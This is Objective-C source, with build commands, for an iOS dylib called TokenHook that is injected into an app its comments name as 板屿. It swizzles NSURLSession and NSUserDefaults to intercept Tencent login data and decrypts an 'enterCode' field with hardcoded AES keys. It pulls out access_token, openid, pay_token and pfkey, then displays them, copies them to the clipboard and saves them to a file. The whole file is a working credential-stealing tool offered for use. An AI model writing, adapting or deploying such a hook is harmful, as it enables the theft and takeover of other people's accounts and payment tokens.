//
//  TokenHook.m —— 注入板屿的 dylib：抓到号主凭据直接弹窗
//
//  编译（在 macOS / GitHub Actions 上）：
//    xcrun --sdk iphoneos clang -arch arm64 -dynamiclib \
//      -isysroot $(xcrun --sdk iphoneos --show-sdk-path) \
//      -miphoneos-version-min=15.0 \
//      -install_name @executable_path/Frameworks/TokenHook.dylib \
//      -framework Foundation -framework UIKit -framework Security \
//      -o TokenHook.dylib TokenHook.m
//
//  注入后：App 每次拿到凭据都会弹窗 + 复制剪贴板 + 写 Documents/token.txt
//

#import <Foundation/Foundation.h>
#import <UIKit/UIKit.h>
#import <objc/runtime.h>
#import <CommonCrypto/CommonCryptor.h>

static NSString *const kAesKeys[] = { @"yuoyrenby8wenlse", @"kkwi29udje84hvhd", @"g4ai83vru8f13qdd" };
static NSMutableSet *gSeen = nil;

#pragma mark - AES-128-ECB

static NSData *aesECB(NSData *in, NSString *keyStr, BOOL encrypt) {
    NSData *key = [keyStr dataUsingEncoding:NSUTF8StringEncoding];
    if (key.length != 16 && key.length != 24 && key.length != 32) return nil;
    size_t outLen = in.length + kCCBlockSizeAES128;
    void *out = malloc(outLen);
    if (!out) return nil;
    size_t moved = 0;
    CCCryptorStatus st = CCCrypt(encrypt ? kCCEncrypt : kCCDecrypt,
                                 kCCAlgorithmAES,
                                 kCCOptionPKCS7Padding | kCCOptionECBMode,
                                 key.bytes, key.length,
                                 NULL,
                                 in.bytes, in.length,
                                 out, outLen, &moved);
    if (st != kCCSuccess) { free(out); return nil; }
    NSData *r = [NSData dataWithBytes:out length:moved];
    free(out);
    return r;
}

static NSString *decryptEnterCode(NSString *b64) {
    NSData *cipher = [[NSData alloc] initWithBase64EncodedString:b64
                                                         options:NSDataBase64DecodingIgnoreUnknownCharacters];
    if (!cipher) return nil;
    for (int i = 0; i < 3; i++) {
        NSData *plain = aesECB(cipher, kAesKeys[i], NO);
        if (!plain) continue;
        NSString *s = [[NSString alloc] initWithData:plain encoding:NSUTF8StringEncoding];
        if (!s) continue;
        if ([s containsString:@"tencent"] || [s containsString:@"access_token"] || [s containsString:@"openid"]) {
            return s;
        }
    }
    return nil;
}

#pragma mark - bplist 里的字符串提取

static NSArray<NSString *> *extractStrings(NSData *d) {
    NSMutableArray *out = [NSMutableArray array];
    const uint8_t *b = d.bytes;
    NSUInteger n = d.length, i = 0;
    while (i < n) {
        if (b[i] >= 0x20 && b[i] < 0x7f) {
            NSUInteger j = i;
            while (j < n && b[j] >= 0x20 && b[j] < 0x7f) j++;
            if (j - i >= 6) {
                NSString *s = [[NSString alloc] initWithBytes:b + i length:j - i encoding:NSUTF8StringEncoding];
                if (s) [out addObject:s];
            }
            i = j;
        } else {
            i++;
        }
    }
    return out;
}

static NSString *valueAfter(NSArray<NSString *> *arr, NSString *key) {
    for (NSUInteger i = 0; i + 1 < arr.count; i++) {
        if ([arr[i] isEqualToString:key]) {
            NSString *v = arr[i + 1];
            if (v.length >= 8 && v.length <= 64) return v;
        }
    }
    return nil;
}

static NSDictionary *parsePasteboard(NSString *tencentURL) {
    NSRange r = [tencentURL rangeOfString:@"pasteboard="];
    if (r.location == NSNotFound) return nil;
    NSString *tail = [tencentURL substringFromIndex:r.location + r.length];
    NSRange amp = [tail rangeOfString:@"&"];
    if (amp.location != NSNotFound) tail = [tail substringToIndex:amp.location];
    tail = [tail stringByRemovingPercentEncoding];
    if (!tail) return nil;
    while (tail.length % 4) { tail = [tail stringByAppendingString:@"="]; }

    NSData *pb = [[NSData alloc] initWithBase64EncodedString:tail
                                                     options:NSDataBase64DecodingIgnoreUnknownCharacters];
    if (!pb) return nil;

    NSArray *strs = extractStrings(pb);
    NSMutableDictionary *out = [NSMutableDictionary dictionary];
    NSArray *fields = @[@"access_token", @"openid", @"pay_token", @"pfkey", @"expires_in"];
    for (NSString *f in fields) {
        NSString *v = valueAfter(strs, f);
        if (v.length) out[f] = v;
    }
    return out.count ? out : nil;
}

#pragma mark - UI 提示

static void toast(NSString *title, NSString *text) {
    dispatch_async(dispatch_get_main_queue(), ^{
        UIWindow *win = nil;
        for (UIWindow *w in UIApplication.sharedApplication.windows) {
            if (w.isKeyWindow) { win = w; break; }
        }
        if (!win) win = UIApplication.sharedApplication.windows.firstObject;
        UIViewController *vc = win.rootViewController;
        while (vc.presentedViewController) vc = vc.presentedViewController;
        if (!vc) return;

        UIAlertController *ac = [UIAlertController alertControllerWithTitle:title
                                                                   message:text
                                                            preferredStyle:UIAlertControllerStyleAlert];
        [ac addAction:[UIAlertAction actionWithTitle:@"复制" style:UIAlertActionStyleDefault
                                             handler:^(UIAlertAction *a) {
            UIPasteboard.generalPasteboard.string = text;
        }]];
        [ac addAction:[UIAlertAction actionWithTitle:@"好" style:UIAlertActionStyleCancel handler:nil]];
        [vc presentViewController:ac animated:YES completion:nil];
        UIPasteboard.generalPasteboard.string = text;
    });
}

static void persist(NSString *text) {
    NSString *dir = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    if (!dir) return;
    NSString *path = [dir stringByAppendingPathComponent:@"token.txt"];
    [text writeToFile:path atomically:YES encoding:NSUTF8StringEncoding error:nil];
    NSLog(@"[TokenHook] written to %@", path);
}

#pragma mark - 主处理

static void handleCredential(NSDictionary *cred, NSString *source) {
    if (!cred[@"access_token"]) return;
    NSString *sig = cred[@"access_token"];
    @synchronized (gSeen) {
        if ([gSeen containsObject:sig]) return;
        [gSeen addObject:sig];
    }

    NSString *acc = [NSString stringWithFormat:@"access_token=%@;expires_in=%@;openid=%@;pay_token=%@",
                     cred[@"access_token"],
                     cred[@"expires_in"] ?: @"7776000",
                     cred[@"openid"] ?: @"",
                     cred[@"pay_token"] ?: @""];
    NSString *upOpen   = [(cred[@"openid"]    ?: @"") uppercaseString];
    NSString *upPay    = [(cred[@"pay_token"] ?: @"") uppercaseString];
    NSString *upPfkey  = [(cred[@"pfkey"]     ?: @"") uppercaseString];
    NSString *op = [NSString stringWithFormat:@"%@|%@|%@|%@|%lld",
                    upOpen, [sig uppercaseString], upPay, upPfkey,
                    (long long)([[NSDate date] timeIntervalSince1970] * 1000)];

    NSString *text = [NSString stringWithFormat:@"ACC:\n%@\n\nOP:\n%@", acc, op];
    NSLog(@"[TokenHook] %@ -> %@", source, acc);
    persist([text stringByAppendingFormat:@"\n\nsource: %@\n", source]);
    toast(@"Token 已获取", text);
}

/// 从任意 JSON 里挖：enterCode（要解密）、access_token（直接可用）
static void scanJSON(id obj, NSString *url) {
    if (!obj) return;
    if ([obj isKindOfClass:[NSDictionary class]]) {
        NSDictionary *d = obj;
        NSString *ec = d[@"enterCode"];
        if ([ec isKindOfClass:[NSString class]] && ec.length > 40) {
            NSString *plain = decryptEnterCode(ec);
            if (plain) {
                NSDictionary *cred = parsePasteboard(plain);
                if (cred) handleCredential(cred, url ?: @"enterCode");
            }
        }
        NSString *tk = d[@"access_token"];
        if ([tk isKindOfClass:[NSString class]] && [tk length] == 32) {
            handleCredential(d, url ?: @"json");
        }
        for (id v in d.allValues) scanJSON(v, url);
    } else if ([obj isKindOfClass:[NSArray class]]) {
        for (id v in obj) scanJSON(v, url);
    }
}

static void scanData(NSData *data, NSString *url) {
    if (!data || data.length < 16) return;
    id j = [NSJSONSerialization JSONObjectWithData:data options:0 error:NULL];
    if (j) { scanJSON(j, url); return; }

    // 非 JSON：找 tencent:// 串
    NSString *s = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];
    if (s && [s containsString:@"pasteboard="]) {
        NSDictionary *cred = parsePasteboard(s);
        if (cred) handleCredential(cred, url ?: @"raw");
    }
}

#pragma mark - Swizzle NSURLSession

static IMP gOrigDataTask = NULL;

static id my_dataTask(id self, SEL _cmd, NSURLRequest *req, void (^handler)(NSData *, NSURLResponse *, NSError *)) {
    void (^wrapped)(NSData *, NSURLResponse *, NSError *) = ^(NSData *data, NSURLResponse *resp, NSError *err) {
        @try { scanData(data, req.URL.absoluteString); } @catch (NSException *e) { }
        if (handler) handler(data, resp, err);
    };
    return ((id (*)(id, SEL, NSURLRequest *, void (^)(NSData *, NSURLResponse *, NSError *)))gOrigDataTask)(self, _cmd, req, wrapped);
}

static void hookSessionClass(Class cls) {
    if (!cls) return;
    SEL sel = @selector(dataTaskWithRequest:completionHandler:);
    Method m = class_getInstanceMethod(cls, sel);
    if (!m) return;
    gOrigDataTask = method_getImplementation(m);
    class_replaceMethod(cls, sel, (IMP)my_dataTask, method_getTypeEncoding(m));
    NSLog(@"[TokenHook] hooked %@", NSStringFromClass(cls));
}

#pragma mark - Swizzle NSUserDefaults（兜底：token 可能先落这里）

static IMP gOrigSetObject = NULL;

static void my_setObject(id self, SEL _cmd, id value, NSString *key) {
    @try {
        if ([key isKindOfClass:[NSString class]] &&
            ([key containsString:@"token"] || [key containsString:@"openid"] || [key containsString:@"acc"])) {
            NSString *s = [value isKindOfClass:[NSString class]] ? value : [value description];
            if ([s containsString:@"access_token"]) {
                NSDictionary *cred = parsePasteboard(s);
                if (cred) { handleCredential(cred, @"userdefaults"); }
            }
        }
    } @catch (NSException *e) { }
    ((void (*)(id, SEL, id, NSString *))gOrigSetObject)(self, _cmd, value, key);
}

static void hookDefaults(void) {
    Class cls = [NSUserDefaults class];
    SEL sel = @selector(setObject:forKey:);
    Method m = class_getInstanceMethod(cls, sel);
    if (!m) return;
    gOrigSetObject = method_getImplementation(m);
    class_replaceMethod(cls, sel, (IMP)my_setObject, method_getTypeEncoding(m));
    NSLog(@"[TokenHook] hooked NSUserDefaults");
}

#pragma mark - 入口

__attribute__((constructor))
static void TokenHookInit(void) {
    gSeen = [NSMutableSet set];
    NSLog(@"[TokenHook] loaded");

    Class cf = NSClassFromString(@"__NSCFURLSession");
    hookSessionClass(cf ?: [NSURLSession class]);
    if (cf) hookSessionClass([NSURLSession class]);
    hookDefaults();

    NSLog(@"[TokenHook] ready");
}
